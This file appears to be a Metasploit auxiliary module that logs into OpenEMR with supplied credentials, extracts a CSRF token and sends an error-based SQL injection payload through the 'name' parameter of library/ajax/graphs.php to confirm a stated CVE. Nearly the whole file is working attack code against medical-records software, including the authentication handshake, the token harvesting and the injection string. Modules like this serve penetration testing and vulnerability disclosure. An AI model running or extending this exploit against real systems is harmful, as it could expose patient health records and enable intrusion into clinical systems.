##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.1 Authenticated SQL Injection in graphs.php',
        'Description' => %q{
          Authenticated SQL injection (CWE-89) in library/ajax/graphs.php of OpenEMR
          prior to 8.0.0.1. The POST parameter 'name' is concatenated into the
          column-alias position of a SELECT via add_escape_custom(), which escapes
          quotes but not commas, parentheses or subqueries. When 'table' begins with
          'LBF' the vulnerable LBF branch runs, letting an authenticated user with the
          patients/med ACL inject SQL through the alias. The endpoint is CSRF-gated
          (csrf_token_form). This module performs a read-only, error-based confirmation
          by injecting a subquery that references a non-existent table and observing
          the resulting SQL error echoed in the response.
        },
        'Author' => [
          'Rezwanul Haque', # synthesized PoC author
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-32127'],
          ['CWE', '89']
        ],
        'DisclosureDate' => 'Mar 11, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'admin']),
        OptString.new('PASSWORD', [false, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site id', 'default'])
      ]
    )
  end

  # Seed a PHP session, then perform the OpenEMR two-phase login and finalize the
  # session through the main.php?token_main handshake. Uses keep_cookies so the
  # HttpClient maintains the session cookie jar across every request.
  # Returns true on success, false on failure.
  def login
    # Phase 0: seed the PHP session by hitting the login screen.
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login_screen.php'),
      'keep_cookies' => true,
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    unless res
      print_error('No response seeding login session')
      return false
    end

    # Phase 1: POST credentials.
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'keep_cookies' => true,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => datastore['SITE'],
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response to login POST')
      return false
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    if location.include?('login_screen.php') || body.include?('login_screen.php?error=1') || location.include?('error=1')
      print_error('Authentication failed (redirected back to login screen)')
      return false
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected login response code: #{res.code}")
      return false
    end

    # Phase 2 (OpenEMR 7.0.3+): the session is not authenticated until the
    # main.php?token_main=... target is fetched. The one-time token_main appears
    # in the redirect Location OR (more commonly, for a 200 HTML response) embedded
    # in the body's auto-submit form. Extract just the token value to avoid mangling
    # the query string, then GET main.php with it as a proper GET var.
    token = nil
    [location, body].each do |src|
      if src =~ /token_main=([A-Za-z0-9]+)/
        token = Regexp.last_match(1)
        break
      end
    end

    vars = { 'site' => datastore['SITE'] }
    vars['token_main'] = token if token

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main.php'),
      'keep_cookies' => true,
      'vars_get' => vars
    )
    unless res
      print_error('No response finalizing session (token_main)')
      return false
    end

    true
  end

  # Fetch a page (cookies carried by keep_cookies) and regex-extract the
  # csrf_token_form value, handling both attribute orders and the JS/global form.
  def extract_csrf(res)
    return nil unless res && res.body

    body = res.body
    if body =~ /name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/
      Regexp.last_match(1)
    elsif body =~ /value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/
      Regexp.last_match(1)
    elsif body =~ /csrf_token_form["']?\s*[:=]\s*["']([^"']+)["']/
      Regexp.last_match(1)
    end
  end

  # Harvest a csrf_token_form from one of several token-bearing pages (CWE-352 gate).
  def fetch_csrf_token
    sources = [
      ['controller.php'],
      ['interface', 'main', 'finder', 'dynamic_finder.php'],
      ['interface', 'main', 'tabs', 'main.php'],
      ['interface', 'main', 'messages', 'messages.php']
    ]

    sources.each do |parts|
      res = send_request_cgi(
        'method' => 'GET',
        'uri' => normalize_uri(target_uri.path, *parts),
        'keep_cookies' => true,
        'vars_get' => { 'site' => datastore['SITE'] }
      )
      token = extract_csrf(res)
      return token if token && !token.empty?
    end

    nil
  end

  def run
    print_status("Authenticating to OpenEMR at #{peer} as '#{datastore['USERNAME']}' (site '#{datastore['SITE']}')")
    return unless login

    print_good('Authenticated and session finalized')

    print_status('Fetching csrf_token_form (CSRF gate)')
    token = fetch_csrf_token
    if token.nil? || token.empty?
      print_error('Could not obtain csrf_token_form; endpoint is CSRF-gated and will reject the request')
      return
    end
    print_good("Obtained csrf_token_form: #{token}")

    marker = 'amndr_no_such_tbl_x7'
    inject = "xx, (SELECT 1 FROM #{marker}) zz"

    print_status('Sending error-based SQL injection probe to graphs.php')
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'library', 'ajax', 'graphs.php'),
      'keep_cookies' => true,
      'vars_get' => { 'site' => datastore['SITE'] },
      'vars_post' => {
        'csrf_token_form' => token,
        'table' => 'LBFamndr',
        'name' => inject,
        'title' => 't'
      }
    )

    unless res
      print_error('No response from graphs.php')
      return
    end

    body = res.body.to_s

    fail_markers = ['login_screen.php', 'csrfNotVerified', 'authentication', 'Site ID is missing', 'session timeout', 'Session timed out']
    hit = fail_markers.find { |m| body.downcase.include?(m.downcase) }
    if hit
      print_error("Request failed / session or CSRF rejected (saw '#{hit}')")
      return
    end

    unless body.include?('SQL Statement failed')
      print_error('No SQL error in response; target does not appear vulnerable')
      return
    end

    unless body.include?(marker)
      print_error("SQL error present but injected marker '#{marker}' not reflected; cannot confirm injection")
      return
    end

    print_good('Vulnerable: injected subquery triggered an error-based SQL injection in graphs.php')
    evidence = body[/SQL Statement failed[^\n\r<]*#{Regexp.escape(marker)}[^\n\r<]*/]
    evidence ||= body[/.{0,80}#{Regexp.escape(marker)}.{0,80}/]
    print_good("Evidence: #{evidence.to_s.strip}")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'OpenEMR graphs.php Authenticated SQL Injection',
      info: "CVE-2026-32127: injected marker #{marker} reflected in SQL error",
      refs: references
    )
  end
end
